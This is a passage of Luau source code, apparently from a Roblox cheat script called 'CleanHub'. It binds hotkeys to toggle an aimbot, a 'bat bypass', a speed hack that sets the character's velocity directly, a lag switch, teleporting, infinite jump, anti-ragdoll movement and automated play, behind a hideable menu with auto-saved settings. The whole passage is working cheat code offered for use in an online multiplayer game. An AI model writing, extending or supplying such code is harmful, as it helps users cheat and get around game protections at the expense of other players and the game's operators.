		end
		if watchedButtons[object]then
			return
		end
		watchedButtons[object]=true
		object.InputBegan:Connect(function(input)
			if input.UserInputType==Enum.UserInputType.Touch then
				held.touch=true
			end
		end)
		object.InputEnded:Connect(function(input)
			if input.UserInputType==Enum.UserInputType.Touch then
				held.touch=false
			end
		end)
		object.AncestryChanged:Connect(function(_,parent)
			if not parent then
				watchedButtons[object]=nil
				held.touch=false
			end
		end)
	end
	local playerGui=LP:WaitForChild("PlayerGui")
	for _,descendant in ipairs(playerGui:GetDescendants())do
		watchButton(descendant)
	end
	playerGui.DescendantAdded:Connect(function(descendant)
		task.defer(watchButton,descendant)
	end)
	local okSignal,stepSignal=pcall(function()
		return RunService.PreSimulation
	end)
	if not okSignal or not stepSignal then
		stepSignal=RunService.Stepped
	end
	stepSignal:Connect(function()
		pcall(onStep)
	end)
end
do
	local Locomotion={heading=Vector3.zero}
	local INCAPACITATED={
		[Enum.HumanoidStateType.Physics]=true,
		[Enum.HumanoidStateType.Ragdoll]=true,
		[Enum.HumanoidStateType.FallingDown]=true,
	}
	local BRAKE_RATE=10
	local BRAKE_CUTOFF=0.5
	local function incapacitated(humanoid)
		return humanoid.PlatformStand or INCAPACITATED[humanoid:GetState()]==true
	end
	local function scripted()
		return State.batAimbotToggled or State.batBypassEnabled or State.autoLeftEnabled or State.autoRightEnabled
	end
	local function anyMoveKeyDown()
		for key in pairs(MOVE_KEYS)do
			if UIS:IsKeyDown(key)then
				return true
			end
		end
		return false
	end
	local function setPlanar(root,x,z)
		local velocity=root.Velocity
		root.Velocity=Vector3.new(x,velocity.Y,z)
	end
	function Locomotion.drive(root,direction,speed)
		setPlanar(root,direction.X*speed,direction.Z*speed)
	end
	function Locomotion.brake(root,dt)
		local velocity=root.Velocity
		local keep=math.exp(-(dt or 0.016)*BRAKE_RATE)
		local x,z=velocity.X*keep,velocity.Z*keep
		if math.sqrt(x*x+z*z)<BRAKE_CUTOFF then
			x,z=0,0
		end
		setPlanar(root,x,z)
	end
	function Locomotion.readout(character,root)
		local head=character:FindFirstChild("Head")
		local billboard=head and head:FindFirstChild("CleanHubBB")
		local label=billboard and billboard:FindFirstChild("SpeedBillLbl")
		if label then
			label.Text=string.format("%.1f",Vector2.new(root.Velocity.X,root.Velocity.Z).Magnitude)
		end
	end
	function Locomotion.update(dt)
		local character=LP.Character
		local humanoid=character and character:FindFirstChildOfClass("Humanoid")
		local root=character and character:FindFirstChild("HumanoidRootPart")
		if not humanoid or not root then
			return
		end
		if incapacitated(humanoid)then
			Locomotion.heading=Vector3.zero
			return
		end
		if not scripted()then
			local wish=humanoid.MoveDirection
			local speed=Speed.getActive()
			if wish.Magnitude>0 then
				Locomotion.heading=wish
				Locomotion.drive(root,wish,speed)
			elseif State.antiRagdollEnabled and Locomotion.heading.Magnitude>0 and anyMoveKeyDown()then
				Locomotion.drive(root,Locomotion.heading,speed)
			elseif humanoid.FloorMaterial~=Enum.Material.Air then
				Locomotion.brake(root,dt)
			end
		end
		pcall(Locomotion.readout,character,root)
	end
	RunService.RenderStepped:Connect(Locomotion.update)
end
UIS.InputBegan:Connect(function(inp,gp)
	local isKb=inp.UserInputType==Enum.UserInputType.Keyboard
	local isGp=inp.UserInputType==Enum.UserInputType.Gamepad1
		or inp.UserInputType==Enum.UserInputType.Gamepad2
		or inp.UserInputType==Enum.UserInputType.Gamepad3
		or inp.UserInputType==Enum.UserInputType.Gamepad4
	if not isKb and not isGp then
		return
	end
	if UIS:GetFocusedTextBox()then
		return
	end
	if gp and not isGp then
		return
	end
	local kc=inp.KeyCode
	if kc==Enum.KeyCode.Unknown then
		return
	end
	if kc==Keys.speed then
		Speed.toggleCarry()
	elseif kc==Keys.autoLeft then
		local newState=not State.autoLeftEnabled
		if newState then
			AutoPlay.disableRight()
		end
		State.autoLeftEnabled=newState
		if UI.stack.autoLeft then
			UI.stack.autoLeft.setOn(newState)
		end
		if UI.toggles.autoLeft then
			UI.toggles.autoLeft(newState)
		end
		if newState then
			AutoPlay.startLeft()
		else
			AutoPlay.stopLeft()
		end
		Config.request()
	elseif kc==Keys.autoRight then
		local newState=not State.autoRightEnabled
		if newState then
			AutoPlay.disableLeft()
		end
		State.autoRightEnabled=newState
		if UI.stack.autoRight then
			UI.stack.autoRight.setOn(newState)
		end
		if UI.toggles.autoRight then
			UI.toggles.autoRight(newState)
		end
		if newState then
			AutoPlay.startRight()
		else
			AutoPlay.stopRight()
		end
		Config.request()
	elseif kc==Keys.drop then
		if not State.dropEnabled then
			Drop.run()
		end
	elseif kc==Keys.lagger then
		Speed.cycleLagger()
	elseif kc==Keys.tpDown then
		TpDown.now()
		if UI.stack.tpDown then
			UI.stack.tpDown.flash()
		end
	elseif kc==Keys.instaReset then
		Remote.reset()
	elseif kc==Keys.batBypass then
		BatBypass.toggle()
	elseif kc==Keys.batBypassMode then
		BatBypass.cycleMode(1)
	elseif kc==Keys.infJump then
		InfJump.toggle()
	elseif kc==Keys.aimbot then
		State.batAimbotToggled=not State.batAimbotToggled
		if State.batAimbotToggled then
			if State.autoLeftEnabled then
				State.autoLeftEnabled=false
				AutoPlay.stopLeft()
				if UI.stack.autoLeft then
					UI.stack.autoLeft.setOn(false)
				end
			end
			if State.autoRightEnabled then
				State.autoRightEnabled=false
				AutoPlay.stopRight()
				if UI.stack.autoRight then
					UI.stack.autoRight.setOn(false)
				end
			end
			pcall(Aimbot.start)
		else
			Aimbot.stop()
		end
		if UI.stack.aimbot then
			UI.stack.aimbot.setOn(State.batAimbotToggled)
		end
		Config.request()
	elseif kc==Keys.guiHide then
		State.guiVisible=not State.guiVisible
		fadeMenu(State.guiVisible)
		Config.request()
	end
end)
local function toggleMenu()
	State.guiVisible=not State.guiVisible
	fadeMenu(State.guiVisible)
	Config.request()
end
clickButton.MouseButton1Click:Connect(toggleMenu)
if Theme.i~=1 then
	applyMenuBackground(Theme.i)
end
Config.load()
task.spawn(function()
	while true do
		task.wait(3)
		Config.trySave()
	end
end)